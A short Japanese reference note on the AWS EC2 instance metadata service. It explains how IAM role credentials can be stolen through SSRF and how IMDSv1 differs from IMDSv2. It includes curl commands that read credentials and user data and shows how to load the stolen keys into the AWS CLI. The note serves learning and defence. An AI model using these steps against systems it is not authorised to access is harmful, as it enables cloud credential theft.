---
title: IMDS（EC2 のインスタンスメタデータサービス）と認証情報の取得
date: 2026-12-05
category: Cloud
topic: AWS
tags: [cloud, aws, ec2, imds, ssrf]
summary: IMDS は EC2 上のプログラムにインスタンス自身の情報を返す 169.254.169.254 のサービス。IAM ロールの一時認証情報も取れるので、SSRF で狙われる
---

## 概要

IMDS（Instance Metadata Service）は、EC2 インスタンス上で動くプログラムに、そのインスタンス自身の情報（インスタンス ID、ネットワーク設定、ユーザーデータなど）を返すサービス。インスタンスの中から `http://169.254.169.254/` にアクセスすると使える。

インスタンスに IAM ロールが付いていれば、そのロールの一時的な認証情報（アクセスキー・シークレットキー・セッショントークン）もここから取れる。そのため、Web アプリの SSRF などで、インスタンス内から IMDS にリクエストを送らせると認証情報を盗める。

## IMDSv1 と IMDSv2

- IMDSv1: GET を送るだけで値が返る。URL を指定できる SSRF があれば取れる。
- IMDSv2: 先に PUT でトークンを取り、そのトークンをヘッダーに付けないと値が返らない。GET しか送れない SSRF では取れない。

## コマンド

```
# IMDSv1
$ curl http://169.254.169.254/latest/meta-data/iam/security-credentials/
<role_name>
$ curl http://169.254.169.254/latest/meta-data/iam/security-credentials/<role_name>

# IMDSv2
$ TOKEN=$(curl -s -X PUT http://169.254.169.254/latest/api/token \
    -H "X-aws-ec2-metadata-token-ttl-seconds: 21600")
$ curl -s -H "X-aws-ec2-metadata-token: $TOKEN" \
    http://169.254.169.254/latest/meta-data/iam/security-credentials/<role_name>

# ユーザーデータ（起動時スクリプト。パスワードなどが書かれていることがある）
$ curl http://169.254.169.254/latest/user-data
```

取れた認証情報は、環境変数に入れて AWS CLI で使う。

```
$ export AWS_ACCESS_KEY_ID=<AccessKeyId>
$ export AWS_SECRET_ACCESS_KEY=<SecretAccessKey>
$ export AWS_SESSION_TOKEN=<Token>
$ aws sts get-caller-identity
```

## 注意点

- 一時認証情報なので、`AWS_SESSION_TOKEN` を設定し忘れると認証に失敗する。
- 取った認証情報でできることは、インスタンスに付いた IAM ロールの権限で決まる。ロールの権限が広すぎると、1 つの SSRF からアカウント全体に被害が広がる。
